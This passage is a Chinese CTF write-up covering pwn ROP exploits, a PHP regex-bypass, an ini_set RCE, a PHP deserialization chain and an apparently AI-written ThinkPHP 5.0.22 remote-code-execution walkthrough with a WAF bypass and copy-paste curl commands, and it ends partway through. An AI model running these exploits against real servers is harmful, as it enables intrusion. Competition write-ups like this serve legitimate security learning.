└─$ ropper -f pwn --search "pop rsi; ret;"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rsi; ret;

                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/baby_rop]
└─$ ropper -f pwn --search "mov rsi"      
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: mov rsi

[INFO] File: pwn
0x000000000040120f: mov rsi, rdi; ret; 

                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/baby_rop]
└─$ ropper -f pwn --search "pop rdx; ret;"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rdx; ret;

[INFO] File: pwn
0x000000000040120d: pop rdx; ret; 

                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/baby_rop]
└─$ ropper -f pwn --search "ret;"         
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: ret;

[INFO] File: pwn
0x000000000040101a: ret; 

                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/baby_rop]
└─$ ropper -f pwn --search "leave; ret;"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: leave; ret;

[INFO] File: pwn
0x000000000040131c: leave; ret; 
```

**分析**

- syscall 可用，我们用 mov rsi, rdi; ret; 来控制 rsi 即可
- 利用 leave; ret; 将栈迁移到 .bss 段实现二次 rop

##### 5. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("115.231.235.113", 30362)
# r = process(["./pwn"])
#
# elf = ELF("./pwn")
# rop = ROP([elf])
#
# gdb.attach(r, """
# b *0x4012F9
# """)

pop_rdi_ret_elf_addr = 0x401207
mov_rsi_rdi_ret_elf_addr = 0x40120f
pop_rdx_ret_elf_addr = 0x40120d
pop_rax_syscall_elf_addr = 0x401213
pop_rax_syscall_ret_elf_addr = 0x401213

leave_ret_elf_addr = 0x40131c
ret_elf_addr = 0x40101a

main_elf_addr = 0x40121A
main_write_elf_addr = 0x4012CF
main_read_elf_addr = 0x04012E8

payload = cyclic(0x30)
payload += p64(0x404060)
payload += p64(pop_rdi_ret_elf_addr) + p64(0x404060) + p64(mov_rsi_rdi_ret_elf_addr) + p64(pop_rdi_ret_elf_addr) + p64(0) + p64(pop_rdx_ret_elf_addr) + p64(0x100) + p64(pop_rax_syscall_ret_elf_addr) + p64(0)
payload += p64(leave_ret_elf_addr)
r.sendafter(b"input something: ", payload)

sleep(1)

payload = b"/flag\x00\x00\x00"
payload += p64(pop_rdi_ret_elf_addr) + p64(0) + p64(mov_rsi_rdi_ret_elf_addr) + p64(pop_rdi_ret_elf_addr) + p64(0x404060) + p64(pop_rdx_ret_elf_addr) + p64(0) + p64(pop_rax_syscall_ret_elf_addr) + p64(2)
payload += p64(pop_rdi_ret_elf_addr) + p64(0x404060) + p64(mov_rsi_rdi_ret_elf_addr) + p64(pop_rdi_ret_elf_addr) + p64(3) + p64(pop_rdx_ret_elf_addr) + p64(0x100) + p64(pop_rax_syscall_ret_elf_addr) + p64(0)
payload += p64(pop_rdi_ret_elf_addr) + p64(0x404060) + p64(mov_rsi_rdi_ret_elf_addr) + p64(pop_rdi_ret_elf_addr) + p64(0x1) + p64(pop_rdx_ret_elf_addr) + p64(0x100) + p64(pop_rax_syscall_ret_elf_addr) + p64(1)
r.sendline(payload)

r.interactive()
r.close()
```

```shell
[*] Switching to interactive mode
flag{6fU9jIyTmarX2EMwJHvQY7SpLuqVbzAN}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{6fU9jIyTmarX2EMwJHvQY7SpLuqVbzAN}
```



### easyeasyeasy

#### 题目介绍

> 什么出题人，出这么难得题目，Easy==Hard，太难了吧！

---

#### 解题过程

##### 1. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  __int16 v4; // [rsp+Eh] [rbp-112h] BYREF
  _BYTE v5[264]; // [rsp+10h] [rbp-110h] BYREF
  unsigned __int64 v6; // [rsp+118h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  init(argc, argv, envp);
  memset(v5, 0, 0x100u);
  printf("you>");
  __isoc99_scanf("%d", &v4);
  if ( v5[v4 % 256] )
    system("/bin/sh");
  return 0;
}
```

**分析**

- 变量覆盖

##### 2. 具体攻击

```shell
nc 115.231.235.113 30499
you>111111111111111111111111111111111111111111
ls
bin
dev
easyeasyeasy
flag
lib
lib32
lib64
cat flag
flag{b116de9c77eb72c730a6e312d9828b18}
```

---

#### 题目答案

##### Flag

```flag
flag{b116de9c77eb72c730a6e312d9828b18}
```



### roprop

#### 题目介绍

> 唉！这个gift是什么？

---

#### 解题过程

##### 1. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v3; // edx
  int v4; // ecx
  int v5; // r8d
  int v6; // r9d
  int v7; // ecx
  int v8; // r8d
  int v9; // r9d
  _QWORD v11[4]; // [rsp+0h] [rbp-20h] BYREF

  init(argc, argv, envp);
  _printf((unsigned int)"welcome to xswctf!!", (_DWORD)argv, v3, v4, v5, v6, v11[0]);
  memset(&v11[1], 0, 24);
  IO_puts("here is a gift.");
  _printf((unsigned int)"%p\n", (unsigned int)gift, (unsigned int)gift, v7, v8, v9, 0);
  _libc_read(0, v11, 80);
  return 0;
}
```

**分析**

- 最简单的ROP

- ```shell
  pop rdi; ret;
  "/bin/sh";
  ret;
  system@plt;
  ```

##### 2. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("115.231.235.113", 30504)
# r = process(["./pwn"])

elf = ELF("./pwn")
rop = ROP([elf])

# gdb.attach(r, """
# b *0x401884
# """)

pop_rdi_ret_elf_addr = rop.find_gadget(["pop rdi", "ret"])[0]
ret_elf_addr = rop.find_gadget(["ret"])[0]

bin_sh_elf_addr = 0x4a60d0 + 0x10
system_elf_addr = 0x404c60

payload = cyclic(0x20)
payload += p64(0xdeadbeef)
payload += p64(pop_rdi_ret_elf_addr) + p64(bin_sh_elf_addr) + p64(ret_elf_addr) + p64(system_elf_addr)
r.sendafter(b"gift", payload)

r.interactive()
r.close()
```

```shell
[*] Switching to interactive mode
.
0x4a60d0
$ ls
bin
dev
flag
lib
pwn
$ cat flag
xswctf{yOU_Are_7he_Bes7_PWNEr_60176cd8c73e}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
xswctf{yOU_Are_7he_Bes7_PWNEr_60176cd8c73e}
```



### XS Club

#### 题目介绍

> XS-Club 今晚开业啦，冲冲冲！（记得带上你的会员邀请码哦 ^_^）

---

#### 解题过程

```shell
1. printf 泄露栈上指针指向的 libc 地址计算出 libc_base
2. 通过 read open strcmp 盲注 flag
```



### learnheap

#### 题目介绍

> tcachebin double free 从0到0.1

---

#### 解题过程

```shell
1. UAF 泄露后计算 libc_base
2. Double Free 形成循环链表
3. Tcache 毒化劫持 __free_hook
4. GetShell
```



### signin

#### 题目介绍

> Pwn 堆签到题。

---

#### 解题过程

```shell
1. UAF 泄露并计算 libc_base
2. Tcache 毒化劫持 __malloc_hook
3. GetShell
```



## Web



### V我50

#### 题目介绍

> 试试大声说出：v我50！

---

#### 解题过程

##### 1. 扫描题目

```shell
python dirsearch.py -u http://115.231.235.113:30528/ -e *
```

```shell
[12:43:44] 200 -   304B - /index.php
[12:43:44] 200 -   304B - /index.php/login/
[12:43:50] 403 -   223B - /server-status/
[12:43:54] 200 -   825B - /www.zip
```

**分析**

- `/www.zip`下载源码

##### 2. 查看源码

```php
<?php
error_reporting(0);
highlight_file(__FILE__);

$input = $_POST['a'];
if (isset($input)) {
    if (substr($input, 0, 5) == "vme50" and substr($input, -1, 1) == "!") {
        if ($input == "vme50!") {
            die("Speak a little louder, I can't hear you!");
        }
        if (preg_match('/vme50.+?!/is', $input)) {
            die("xing bu xing a.Speak much louder!");
        }
        system("cat /flag");
    } else
        echo "Bie lai zhan bian!!!";
}
```

**分析**

- 前面五个字符要是`vme50`，最后一个字符要是`!`
- 但是输入不能是`vme50!`也不能是`vme50(...)!`
- 我们这里要用`preg_match`的漏洞绕过
- 服务响应头是`Apache/2.4.10 (Debian) PHP/5.4.45` ，老版本 PHP 的`pcre.backtrack_limit` 很小。如果传入超长字符串，PCRE 会触发`PREG_BACKTRACK_LIMIT_ERROR` ，于是`preg_match` 返回`false` （在 if 中视为假）

##### 3. 编写脚本

```python
import requests
r = requests.post("http://115.231.235.113:30528/flagflagflaghhh.php", data={"a": "vme50" + "A"*1000000 + "!"})
print(r.text[-100:])
```

```shell
flag{haHa_tHiS_Is_V_mE50_F1@G_7d2a9c1e4b}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{haHa_tHiS_Is_V_mE50_F1@G_7d2a9c1e4b}
```

---

#### 漏洞原理

老版本 PHP 的`pcre.backtrack_limit` 很小。如果传入超长字符串，PCRE 会触发`PREG_BACKTRACK_LIMIT_ERROR` ，于是`preg_match` 返回`false`

---

#### 漏洞修复

更新PHP



### pphphp

#### 题目介绍

> 不是哥们？过滤得这么狠，这还怎么RCE啊？

---

#### 解题过程

##### 1. 查看题目

```php
<?php
ini_set($_GET["key"], $_GET["value"]);
$test = $_GET["test"];

if(is_string($test) && !preg_match("/[0-9]|[a-z]|\(|\)|\[|\]|\{|\}|\<|\>|\'|\"|`/i", $test)){
    eval($test);
} else {
    echo "HACKER!!!!!!!!!!!!!!!!!!!!!!";
}

highlight_file(__FILE__);
?>
```

**分析**

- 题目`waf`了数字、字母、各种符号
- 注意到`ini_set`，给我们提供了修改`PHP_INI_ALL`配置的机会，我们可以将`preg_match`的回溯上限设为`0`，这样`preg_match`一执行，就会超过上限，返回`false`
- 即，`key=pcre.backtrack_limit`，`value=0`

##### 2. 具体攻击

```shell
?key=pcre.backtrack_limit&value=0&test=system('cat /flag');
```

```shell
xswctf{aa15a0797f57}
```

---

#### 题目答案

##### Payload

```payload
?key=pcre.backtrack_limit&value=0&test=system('cat /flag');
```

##### Flag

```flag
xswctf{aa15a0797f57}
```

---

#### 漏洞原理

题目提供了可控的危险函数`ini_set()`

---

#### 漏洞修复

不要让用户直接可控`ini_set()`



### 原来我们是正规军

#### 题目介绍

> 这是一个只因宗弟子修炼宗门绝学唱跳rap篮球的平台，应该非常安全，没有漏洞 ....吗？

---

#### 解题过程

##### 1. 查看题目

```html
<body>
    <div class="container">
        <div class="card">
            <!-- 头部 -->
            <div class="logo">
                <div class="basketball-icon"></div>
                <span>篮球·唱·跳·Rap</span>
            </div>
            
            <!-- 中间是只鸡 -->
            <div class="chicken">
                <div class="chicken-img">🐔</div>
            </div>
            
            <!-- 简洁提示框 -->
            <div class="hint-box">
                <div class="hint-title">
                    <div class="hint-icon">!</div>
                    <div class="hint-text">🎯 真相藏在代码里 — 试着读取一下吧</div>
                </div>
                <div style="display: flex; flex-direction: column; align-items: center;">
                    <div class="param-hint">
                        flag{the_real_flag_is_in_the_root}
                    </div>
                    <div class="param-desc">
                        <span>📋 只允许当前目录哦</span>
                    </div>
                </div>
            </div>
            
            <!-- 终极目标 -->
            <div style="margin: 15px 0 5px;">
                <div class="flag-tip">
                    <span>🏆</span>
                </div>
            </div>
            
            <!-- 底部 -->
            <div class="footer">
                <span>🐘 PHP 7.4</span>
                <span class="badge">@篮球·唱·跳·Rap</span>
            </div>
        </div>
    </div>
    
    <script>
        console.log('%c🏀 篮球·唱·跳·Rap', 'font-size:20px; color: #e64c2e; font-weight: bold;');
        console.log('%c🐔 ?file是什么', 'font-size:16px; color: #ffb800;');
        console.log('%c🔍 读取 index.php 开始你的旅程', 'font-size:14px; color: #7c8b9a;');
    </script>
</body>
</html>
```

**分析**

- 源码暴露了?file接口，`?file是什么`
- 我们用?file查看一下`index.php`

##### 2. 查看源码

`?file=index.php`

```php
<?php

error_reporting(0);

class Basketball{
    public $court;
    public function __destruct(){
        die("what can i say ".$this->court);
    }
}

class Sing{
    public $football;
    public $Dance;
    public $Rap;
    public $basketball;
    public $Beat;
    public $Lyrics;
    public $Rhythm;
    public function __set($name,$key){
        if(!preg_match(("/SplFileObject|SplTempFileObject|DirectoryIterator|RecursiveDirectoryIterator|FilesystemIterator|GlobIterator|ZipArchive/i"), $this->Rap)){
        $this->Beat = $key;
        $Microphone = $this->Dance;
        $Move = $this->Rap;
        $Microphone->$Move($this->Beat);
        }
       
    }
    public function __call($func,$args){
        if(!preg_match("/exec|popen|popens|system|shell_exec|assert|eval|print|printf|array_keys|sleep|pack|array_pop|array_filter|highlight_file|show_source|file_put_contents|call_user_func|passthru|curl_exec/i", $args[0])){
            $performer = new $func($args[0]);
            $flow = $this->Lyrics;
            if($this->football!=$this->basketball&&md5($this->football)==md5($this->basketball)){
               $performer->$flow($this->Rhythm);
            }
        }
        else{
            die("no no no, you can't do that");
        }
    }
}

class Dance{
    public $movement;
    public $gesture;
    public function __tostring(){
        $action = $this->movement;
        $action();
        return '';
    }
}

class Rap{
    public $verse;
    public $hook;
    public $flow;
    public function __invoke(){
        $v = $this->verse;
        $h = $this->hook;
        $f = $this->flow;
        $v->$h = $f;
    }
}


if(isset($_GET['file'])){
    $file = $_GET['file'];
  
    if(strpos($file, '..') !== false || strpos($file, '/') !== false){
        die("No no no, you can't do that");
    }
    $content = file_get_contents($file);
    if($content === false){
        die("File not found");
    }
  
    header('Content-Type: text/plain');
    echo $content;
    exit;
}


if(isset($_POST['kun'])){
    $a = unserialize($_POST['kun']);
    throw new Exception("I know what you want to do, but I won't let you do that");
}

?>
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>篮球·唱·跳·Rap</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', 'Microsoft YaHei', sans-serif;
        }
        
        body {
            background: #f5f7fa;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        
        .container {
            max-width: 700px;
            width: 100%;
        }
        
        .card {
            background: #ffffff;
            border-radius: 32px;
            box-shadow: 0 15px 35px rgba(0, 0, 0, 0.05);
            padding: 50px 40px;
            color: #1a1e24;
            text-align: center;
            border: 1px solid #eaeef2;
            position: relative;
            overflow: hidden;
        }
        
        .card::before {
            content: "🐔";
            position: absolute;
            bottom: -20px;
            right: -20px;
            font-size: 180px;
            opacity: 0.03;
            transform: rotate(-10deg);
            pointer-events: none;
        }
        
        .logo {
            display: flex;
            justify-content: center;
            align-items: center;
            gap: 12px;
            margin-bottom: 20px;
            flex-wrap: wrap;
        }
        
        .logo span {
            font-size: 48px;
            font-weight: 700;
            color: #e64c2e;
            letter-spacing: 4px;
            text-shadow: 0 2px 10px rgba(230, 76, 46, 0.1);
        }
        
        .basketball-icon {
            width: 60px;
            height: 60px;
            background: radial-gradient(circle at 35% 35%, #ff8c5a, #e64c2e);
            border-radius: 50%;
            border: 4px solid #ffb800;
            box-shadow: 0 5px 15px rgba(230, 76, 46, 0.2);
            position: relative;
            animation: bounce 2s infinite ease-in-out;
        }
        
        .basketball-icon::before {
            content: "";
            position: absolute;
            width: 100%;
            height: 100%;
            border: 2px solid rgba(255, 255, 255, 0.4);
            border-radius: 50%;
            top: -3px;
            left: -3px;
            border-style: dashed;
        }
        
        @keyframes bounce {
            0%, 100% { transform: translateY(0); }
            50% { transform: translateY(-10px); }
        }
        
        .chicken {
            margin: 30px 0;
            position: relative;
        }
        
        .chicken-img {
            font-size: 140px;
            line-height: 1;
            filter: drop-shadow(0 10px 20px rgba(0, 0, 0, 0.08));
            animation: float 4s infinite ease-in-out;
        }
        
        @keyframes float {
            0%, 100% { transform: translateY(0px); }
            50% { transform: translateY(-15px); }
        }
        
        .hint-box {
            background: #f8f9fc;
            border-radius: 20px;
            padding: 25px 30px;
            margin: 25px 0 15px;
            border: 1px solid #edf2f7;
            border-left: 6px solid #ffb800;
            text-align: left;
        }
        
        .hint-title {
            display: flex;
            align-items: center;
            gap: 12px;
            margin-bottom: 15px;
        }
        
        .hint-icon {
            background: #ffb800;
            color: white;
            width: 32px;
            height: 32px;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            font-weight: 900;
            font-size: 18px;
        }
        
        .hint-text {
            color: #2c3e50;
            font-size: 18px;
            font-weight: 600;
        }
        
        .param-hint {
            background: #f0f3f7;
            padding: 12px 20px;
            border-radius: 12px;
            font-family: 'Courier New', monospace;
            font-size: 22px;
            color: #e64c2e;
            border: 1px dashed #ffb800;
            display: inline-block;
            margin-top: 5px;
            font-weight: 600;
            letter-spacing: 2px;
        }
        
        .param-desc {
            color: #7c8b9a;
            font-size: 15px;
            margin-top: 12px;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        
        .footer {
            margin-top: 35px;
            color: #9aa6b2;
            font-size: 13px;
            border-top: 1px solid #edf2f7;
            padding-top: 25px;
            display: flex;
            justify-content: center;
            gap: 20px;
            flex-wrap: wrap;
        }
        
        .footer span {
            display: flex;
            align-items: center;
            gap: 5px;
        }
        
        .badge {
            background: #f0f3f7;
            padding: 4px 12px;
            border-radius: 30px;
            font-size: 12px;
            color: #4a5c6a;
        }
        
        .flag-tip {
            background: #fff4e5;
            color: #e64c2e;
            padding: 8px 18px;
            border-radius: 30px;
            font-size: 14px;
            display: inline-flex;
            align-items: center;
            gap: 8px;
            border: 1px solid #ffe0b3;
            margin-top: 10px;
            font-weight: 500;
        }
        
        @media (max-width: 600px) {
            .card { padding: 35px 25px; }
            .logo span { font-size: 36px; }
            .chicken-img { font-size: 100px; }
            .param-hint { font-size: 18px; }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="card">
            <!-- 头部 -->
            <div class="logo">
                <div class="basketball-icon"></div>
                <span>篮球·唱·跳·Rap</span>
            </div>
            
            <!-- 中间是只鸡 -->
            <div class="chicken">
                <div class="chicken-img">🐔</div>
            </div>
            
            <!-- 简洁提示框 -->
            <div class="hint-box">
                <div class="hint-title">
                    <div class="hint-icon">!</div>
                    <div class="hint-text">🎯 真相藏在代码里 — 试着读取一下吧</div>
                </div>
                <div style="display: flex; flex-direction: column; align-items: center;">
                    <div class="param-hint">
                        flag{the_real_flag_is_in_the_root}
                    </div>
                    <div class="param-desc">
                        <span>📋 只允许当前目录哦</span>
                    </div>
                </div>
            </div>
            
            <!-- 终极目标 -->
            <div style="margin: 15px 0 5px;">
                <div class="flag-tip">
                    <span>🏆</span>
                </div>
            </div>
            
            <!-- 底部 -->
            <div class="footer">
                <span>🐘 PHP 7.4</span>
                <span class="badge">@篮球·唱·跳·Rap</span>
            </div>
        </div>
    </div>
    
    <script>
        console.log('%c🏀 篮球·唱·跳·Rap', 'font-size:20px; color: #e64c2e; font-weight: bold;');
        console.log('%c🐔 ?file是什么', 'font-size:16px; color: #ffb800;');
        console.log('%c🔍 读取 index.php 开始你的旅程', 'font-size:14px; color: #7c8b9a;');
    </script>
</body>
</html>
```

**分析**

- 反序列化漏洞
- 不过说实话我一开始看到，**echo file_get_contents($_GET ('file'))**这种结构，想到的是**CVE-2024-2961**，不过细想一下觉得应该不可用

##### 3. 编写脚本

```php
<?php
class Basketball{ public $court; }
class Sing{
    public $football;
    public $Dance;
    public $Rap;
    public $basketball;
    public $Beat;
    public $Lyrics;
    public $Rhythm;
}
class Dance{ public $movement; public $gesture; }
class Rap{ public $verse; public $hook; public $flow; }

$outer = new Dance();
$outer->movement = $rap = new Rap();
$rap->verse = $s1 = new Sing();
$rap->hook = "whatever";
$rap->flow = "readfile";

$s1->Rap   = "ReflectionFunction";
$s1->Dance = $s2 = new Sing();
$s2->football   = "QNKCDZO";
$s2->basketball = "240610708";
$s2->Lyrics     = "invoke";
$s2->Rhythm     = "/flag";

$b = new Basketball();
$b->court = $outer;
echo serialize($b);
```

```shell
O:10:"Basketball":1:{s:5:"court";O:5:"Dance":2:{s:8:"movement";O:3:"Rap":3:{s:5:"verse";O:4:"Sing":7:{s:8:"football";N;s:5:"Dance";O:4:"Sing":7:{s:8:"football";s:7:"QNKCDZO";s:5:"Dance";N;s:3:"Rap";N;s:10:"basketball";s:9:"240610708";s:4:"Beat";N;s:6:"Lyrics";s:6:"invoke";s:6:"Rhythm";s:5:"/flag";}s:3:"Rap";s:18:"ReflectionFunction";s:10:"basketball";N;s:4:"Beat";N;s:6:"Lyrics";N;s:6:"Rhythm";N;}s:4:"hook";s:8:"whatever";s:4:"flow";s:8:"readfile";}s:7:"gesture";N;}}
```

##### 4. 具体攻击

```python
import requests

url = "http://115.231.235.113:30019/"
payload = r'''O:10:"Basketball":1:{s:5:"court";O:5:"Dance":2:{s:8:"movement";O:3:"Rap":3:{s:5:"verse";O:4:"Sing":7:{s:8:"football";N;s:5:"Dance";O:4:"Sing":7:{s:8:"football";s:7:"QNKCDZO";s:5:"Dance";N;s:3:"Rap";N;s:10:"basketball";s:9:"240610708";s:4:"Beat";N;s:6:"Lyrics";s:6:"invoke";s:6:"Rhythm";s:5:"/flag";}s:3:"Rap";s:18:"ReflectionFunction";s:10:"basketball";N;s:4:"Beat";N;s:6:"Lyrics";N;s:6:"Rhythm";N;}s:4:"hook";s:8:"whatever";s:4:"flow";s:8:"readfile";}s:7:"gesture";N;}'''

r = requests.post(url, data={"kun": payload}, timeout=10)
print(r.status_code)
print(r.text)
```

```shell
xswctf{c36e39a9b781}
what can i say
```

---

#### 题目答案

##### 脚本

```php
脚本如上
```

##### Flag

```flag
xswctf{c36e39a9b781}
```



### easy_cms

#### 题目介绍

> 小李同学安装了thinkphp框架，却发现框架有漏洞。决定尝试修复一下，发现搞不懂thinkphp路由关系，最终采取其他方式....（搞不定理由我还搞不定你？）

---

#### 解题过程

##### 1. 扫描网址

```shell
python dirsearch.py -u uri -e *
```

```shell
...
```

**分析**

- 理论上是要扫的，但是我这里直接盲猜`robots.txt`了
- 注意这个网站的服务有点那啥，不要用校园网扫描和下载文件

##### 2. 查看题目

```shell
/robots.txt
```

```shell
User-agent: *
Disallow:www.zip
```

```shell
/www.zip
```

```shell
download
```

##### 3. 查看源码

这里是一个很大的标准化项目，我们就直接用**AI**了

> # ThinkPHP 5.0.22 命令执行 Writeup
>
> > 目标：`http://115.231.235.113:30061/`
> > 结果：`xswctf{c5df30edaa87}`
> > 难度：入门（会复制命令即可复现）
>
> ---
>
> ## 一、先确认目标是什么
>
> 访问首页，页面底部能看到：
>
> ```
> ThinkPHP V5
> ```
>
> 本地源码 `thinkphp/base.php` 中定义：
>
> ```php
> define('THINK_VERSION', '5.0.22');
> ```
>
> **结论：ThinkPHP 5.0.22，存在公开的 URL 路由远程代码执行（RCE）。**
>
> ---
>
> ## 二、漏洞原理（30 秒版）
>
> ThinkPHP 支持兼容模式路由 `?s=模块/控制器/操作`。
>
> 1. 控制器名如果带 `\`，会被当成**完整命名空间**直接加载，例如 `think\app` 就是框架核心类 `\think\App`。
> 2. `think\App` 类里有一个 `invokeFunction($function, $vars)` 方法，内部用 `ReflectionFunction` 执行任意 PHP 函数。
> 3. 框架会把请求参数自动绑定到这个方法的参数上。
>
> 所以只要让控制器解析成 `think\app`、操作解析成 `invokefunction`，再传 `function` 和 `vars`，就能执行任意函数。
>
> ---
>
> ## 三、标准 EXP（先背下来）
>
> ```text
> http://目标/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id
> ```
>
> 更简单的等价写法（直接执行命令）：
>
> ```text
> http://目标/index.php?s=index/think\app/invokefunction&function=shell_exec&vars[0]=id
> ```
>
> Windows PowerShell 里 `curl` 是别名，必须用 `curl.exe`，并加 `-g` 关闭 `[ ]` 通配：
>
> ```powershell
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"
> ```
>
> ---
>
> ## 四、第一次尝试失败：WAF 拦截
>
> 直接发上面的请求，返回的是：
>
> ```
> curl: (56) Recv failure: Connection was reset
> ```
>
> 不是 403、不是 404，而是**连接被直接重置**。这是典型的 WAF / IPS 行为（如 mod_security 的 drop 动作）。
>
> 做二分测试可以发现规律：
>
> | URL 里的 `s` 参数                          | 结果        |
> | ------------------------------------------ | ----------- |
> | `index/foo\bar`                            | 404（正常） |
> | `index/app\invokefunction`                 | 404（正常） |
> | `index/think\app`                          | 连接重置    |
> | `index/THINK\APP`                          | 连接重置    |
> | `index/%5C%74%68%69%6E%6B%5Capp`（全编码） | 连接重置    |
>
> **结论：WAF 会把 URL 解码后匹配 `think\`，大小写、URL 编码都绕不过去。**
>
> 顺带测试发现：把 `think\app` 放在 **POST body** 里不会被拦（WAF 只检查 URL），这为后面的绕过提供了线索。
>
> ---
>
> ## 五、关键绕过：strip_tags 拆词
>
> 看框架源码 `thinkphp/library/think/App.php` 的 `module()` 方法：
>
> ```php
> // 获取控制器名
> $controller = strip_tags($result[1] ?: $config['default_controller']);
> $controller = $convert ? strtolower($controller) : $controller;
> ```
>
> 控制器名在加载前会经过 `strip_tags()`，而 `strip_tags('th<a>ink\app')` 的结果是：
>
> ```
> think\app
> ```
>
> 于是构造：
>
> ```text
> index/th<a>ink\app/invokefunction
> ```
>
> - WAF 看到的字符串是 `th<a>ink\app`，**不包含 `think\`**，放行；
> - ThinkPHP 经过 `strip_tags` 后得到 `think\app`，成功加载核心类。
>
> URL 编码后：
>
> ```text
> index/th%3Ca%3Eink%5Capp/invokefunction
> ```
>
> 验证：
>
> ```powershell
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction"
> ```
>
> 返回 **500**（缺少 `function` 参数导致 `ArgumentCountError`），说明路由已经打通、代码已经执行到 `invokeFunction`。
>
> ---
>
> ## 六、拿到命令执行
>
> 先验证函数调用能力：
>
> ```powershell
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=strlen&vars[0]=abc"
> ```
>
> 返回 `3`，说明参数绑定 + 函数调用完全可用。
>
> 再试命令执行：
>
> ```powershell
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=shell_exec&vars[0]=id"
> ```
>
> 返回：
>
> ```
> uid=33(www-data) gid=33(www-data) groups=33(www-data)
> ```
>
> **成功获得 www-data 权限的命令执行。**
>
> 注意被过滤的情况：
>
> | 函数                                         | 结果                |
> | -------------------------------------------- | ------------------- |
> | `system` / `exec` / `passthru`               | 500（被禁用或拦截） |
> | `file_get_contents` / `readfile` / `scandir` | 500（被禁用或拦截） |
> | `shell_exec`                                 | 正常执行            |
>
> ---
>
> ## 七、找 flag 并读取
>
> 先列根目录（注意：`ls`、`cat`、`head` 等关键字会被 WAF 拦截，换等价命令）：
>
> ```powershell
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=shell_exec&vars[0]=dir%20/"
> ```
>
> 输出中可以看到根目录下有：
>
> ```
> FL4G
> ```
>
> 确认是 20 字节的可读文件后，读取内容（`cat` 被拦，用 `base64` 或 `strings`）：
>
> ```powershell
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=shell_exec&vars[0]=base64%20/FL4G"
> ```
>
> 返回：
>
> ```
> eHN3Y3Rme2M1ZGYzMGVkYWE4N30=
> ```
>
> Base64 解码：
>
> ```
> xswctf{c5df30edaa87}
> ```
>
> 也可以直接用：
>
> ```powershell
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=shell_exec&vars[0]=strings%20/FL4G"
> ```
>
> ---
>
> ## 八、完整复现流程（复制即用）
>
> ```powershell
> # 1. 验证 RCE
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=shell_exec&vars[0]=id"
> 
> # 2. 列根目录
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=shell_exec&vars[0]=dir%20/"
> 
> # 3. 读 flag
> curl.exe -g -s "http://115.231.235.113:30061/index.php?s=index/th%3Ca%3Eink%5Capp/invokefunction&function=shell_exec&vars[0]=base64%20/FL4G"
> ```
>
> Linux / macOS 下把 `curl.exe` 换成 `curl` 即可，命令完全相同。
>
> URL 编码速查：
>
> | 字符 | 编码  |
> | ---- | ----- |
> | 空格 | `%20` |
> | `<`  | `%3C` |
> | `>`  | `%3E` |
> | `\`  | `%5C` |
>
> ---
>
> ## 九、调用链（想深入时看）
>
> ```text
> App::run()
>   -> routeCheck()              解析 s 参数
>   -> Route::parseUrl()         得到 module / controller / action
>   -> App::module()
>        -> strip_tags($controller)   <-- 绕过点
>        -> Loader::controller()      加载 think\App
>        -> App::invokeMethod()
>             -> bindParams()          把 function / vars 绑定成参数
>             -> App::invokeFunction()
>                  -> ReflectionFunction($function)->invokeArgs($vars)
>                       -> 任意函数执行
> ```
>
> ---
>
> ## 十、修复建议
>
> 1. 升级到 ThinkPHP 5.0.24+ / 5.1.32+ 及以上版本（该 RCE 的修复版本）。
> 2. 生产环境关闭 `app_debug`，不要把框架版本暴露在页面上。
> 3. WAF 只能缓解，不能替代框架升级——本例中 `strip_tags` 绕过就是典型例子。

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
